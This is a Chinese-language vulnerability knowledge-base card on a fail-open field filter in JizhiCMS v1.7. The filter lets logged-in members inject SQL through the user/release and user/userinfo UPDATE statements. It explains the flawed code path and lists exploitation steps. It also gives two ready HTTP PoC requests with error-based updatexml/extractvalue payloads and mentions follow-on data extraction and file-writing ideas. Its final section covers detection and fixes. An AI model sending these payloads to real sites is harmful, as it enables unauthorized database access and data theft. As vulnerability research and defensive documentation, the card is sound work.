---
id: web-generic-sqli-jizhicms-user-update-fail-open-raw-post
title: 极致CMS 用户端 release/userinfo 字段过滤 fail-open：get_fields_data 查不到字段即原样返回 POST 数组，Model::update 全字段拼接致 id/molds/tid 与 province/city/address 注入
type: scenario
domain: web
path: web/generic/sqli
technique: jizhicms-user-update-fail-open-sqli
tags:
- php
- cms
- jizhicms
- sqli
- update
- mass-assignment
- code-audit
- fail-open
cve: []
severity: high
confidence: high
affected_versions: 极致CMS v1.7（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T04:00:46+08:00'
  notes: 已对照原文与图12/13/17/18/19核对：frparam 无参返回原始请求数组、get_fields_data 前台按 isshow=1 查字段且查不到时返回原数组（图12 调试显示 molds=article 时 fields=[]）、Model::update 将每个键值单引号拼接进 UPDATE SET；图13 release id 注入、图17/18/19 userinfo province/city/address 注入均回显 XPATH syntax error 与 root@localhost，与卡内两处入口与形态一致。affected_versions 保留 v1.7（原文审计对象版本，未给修复区间，正确）；无 sources/source_url/文章ID；dedup top 为自身，comment-add/frphp-route 卡为不同链；dup-scan 无本篇 pair。未验证点：未复跑；图14-16 为过程截图按策略性未读。
url: /docs/web/generic/sqli/web-generic-sqli-jizhicms-user-update-fail-open-raw-post/
draft: false
kb_aliases:
- 极致CMS 前台 UPDATE 注入
- get_fields_data 过滤失效
- frparam 无参原始数组
- user/release 注入
- user/userinfo 注入
- updatexml 报错注入
---

## 一句话结论

极致CMS v1.7 的 `UserController::release()` 与 `userinfo()` 都先用无参 `frparam()` 取整个 POST 数组，再交给 `get_fields_data()` “按自定义字段表过滤”。但当字段表里查不到对应字段（前台非 admin 只取 `isshow=1` 的字段）时，`get_fields_data()` 直接返回原始数组，未匹配的键值完全没过滤；随后 `Model::update()` 把 `$w` 的每个键值用单引号拼接进 `UPDATE ... SET key='value'`。于是用户可在文章发布处注入 `id/molds/tid`，在资料修改处注入 `province/city/address`，`id` 条件虽被 `(int)` 过滤但 SET 值原样入 SQL，形成报错/时间盲注。

## 原理

- **取参与过滤**：`frparam($str=null)` 在无参时 `return $this->_data`（路由传入的原始请求数组，不做 `format_param`）。`release()`：`$data = $this->frparam();`，再 `$w['tid']=$this->frparam('tid')`（转 int）、`$w['molds']=...`，然后 `$w = get_fields_data($data,$w['molds']);`。`userinfo()`：`$w=$this->frparam();` 逐字段覆盖 tel/pass/sex/username/email/litpic/signature，再 `$w=get_fields_data($w,'member',0);`。
- **fail-open 的过滤函数**：`/Conf/Functions.php::get_fields_data($data,$molds,$isadmin=1)` 先 `M('fields')->findAll(['molds'=>$molds,'isshow'=>1],...)` 取字段配置；前台（`$isadmin=0`）只取前台可见字段。`foreach($fields as $v)` 只处理配置过的字段；若非 admin 的字段表为空或字段名与请求不匹配，循环不执行/不命中，函数原样 `return $data`——`$data` 就是未过滤的原始 POST 数组。原文调试截图（图 12）显示 `molds=article` 时 `$fields=[]`，确认这条路径。
- **sink**：`/FrPHP/lib/Model.php::update($conditions,$row)`：
  ```php
  foreach($row as $key => $value){ $value = '\''.$value.'\''; $vals[] = "{$key} = {$value}"; }
  $sql = "UPDATE {$table} SET {$values} {$where}";
  ```
  值未转义、表名来自 `M($w['molds'])` 也来自原始数组。
- **两处入口**：
  - `release()`：`update(['id'=>$this->frparam('id')], $w)`，条件 id 被 int 化，但 `$w` 中 POST 的 `id/molds/tid` 原值仍在 SET 子句里，均可注入；
  - `userinfo()`：`update(['id'=>$this->member['id']], $w)`，`province/city/address` 等未被单独过滤且不在前台字段表的键原样进入 SET。
- **注入形态**：报错注入 `1' or (updatexml(1,concat(0x7e,(select user()),0x7e),1)) or '` 可直接回显（图 13-19）；错误回显关闭时用 `sleep`/布尔条件。原文指出这是“开发失误”：中间对 tid 的过滤因 `get_fields_data` 返回原始数组而形同虚设（“解释了为什么中间对 tid 进行过滤，但最后依然存在注入”）。
- **为什么成立**：过滤逻辑依赖“字段表一定包含所有业务字段”的乐观假设；字段表为空/字段未配置时选择 fail-open（放行原文），而不是 fail-closed（丢弃未匹配字段），把白名单做成了摆设。

## 触发条件

- 极致CMS v1.7（或同款 `frparam()` 无参返回原始数组 + `get_fields_data()` fail-open + `Model::update()` 拼接的版本）。
- 攻击者拥有前台会员账号（release/userinfo 都需 `checklogin()`）。
- 目标的字段配置中，目标注入字段不在“前台可见字段”列表内（默认/常见配置如此；原文调试 `$fields=[]`）。
- 数据库错误回显开启（报错注入）或可用时间盲注；WAF 未拦截引号/函数名。

## 利用步骤

1. 注册并登录前台会员，进入“发布文章”或“资料修改”页面并抓包。
2. release 注入：POST `/user/release.html`，保持正常表单，额外带上 `molds=article` 与恶意 `id`（或 `tid`/`molds`）值，例如 `id=1' and extractvalue(1,concat(0x7e,(select user()),0x7e)) and '1`。
3. userinfo 注入：POST `/user/userinfo.html`，在 `province`、`city` 或 `address` 填 `1' or (updatexml(1,concat(0x7e,(select user()),0x7e),1)) or '`。
4. 观察响应中的 XPATH/数据库错误回显 `root@localhost` 等（图 13-19），替换查询语句提取数据；错误关闭时用 `sleep(5)` 验证。
5. 进一步可查询管理员/会员表、结合后台文件后缀白名单写文件（原文总结提到向数据库插入 php 后缀的思路，未展开）。

## PoC

```http
POST /user/userinfo.html HTTP/1.1
Host: target
Cookie: PHPSESSID=<已登录会员会话>
Content-Type: application/x-www-form-urlencoded

litpic=&file=&username=13011111111&tel=13011111111&email=333%40qq.com&sex=0&province=1'%20or%20(updatexml(1,concat(0x7e,(select%20user()),0x7e),1))%20or%20'&city=&address=&password=&repassword=&signature=&submit=%E6%8F%90%E4%BA%A4
```

```http
POST /user/release.html HTTP/1.1
Host: target
Cookie: PHPSESSID=<已登录会员会话>
Content-Type: application/x-www-form-urlencoded

ajax=1&molds=article&tid=2&title=x&keywords=x&litpic=&description=x&body=%3Cp%3Ex%3C%2Fp%3E&id=1'%20and%20extractvalue(1,concat(0x7e,(select%20user()),0x7e))%20and%20'1
```

说明：原文在极致CMS v1.7 本地环境实测报错回显（图 17-19 分别为 province/city/address），图 12 为 `$fields=[]` 调试证据；未在真实目标复跑。

## 变体与关联

- 变体：注入字段可换任何“不在前台字段表但会进入 `$w`”的键（`id`、`molds`、`tid`、`province`、`city`、`address` 等）；`molds` 还控制 `M($w['molds'])` 的表名，可尝试表名注入。
- 关联：[[web-generic-sqli-jizhicms-comment-add-id-field-insert]]（同 CMS INSERT 分支的“白名单只删键不转义”）、[[web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert]]（同 CMS 留言 INSERT 注入）、[[web-generic-sqli-jizhicms-frphp-route-raw-param-murl]]（同框架路由参数注入）。
- 边界：字段表配置齐全且前台字段覆盖所有可注入键时 fail-open 不成立；模型改参数化、关闭错误回显且禁盲注、WAF 拦截时失效。

## 检测与防御

- 检测：`/user/release.html`、`/user/userinfo.html` 请求中出现引号、`extractvalue`、`updatexml`、`sleep(`、`select` 等；UPDATE 语句中出现异常字段值/未知列；会员频繁提交带多余 POST 字段的请求。
- 防御：模型层改用 PDO 预处理绑定，表名/列名严格白名单；`get_fields_data` 改为 fail-closed（未匹配字段直接丢弃）并对值统一转义；禁止无参 `frparam()` 直接进入 `add/update`；生产关闭数据库错误回显。
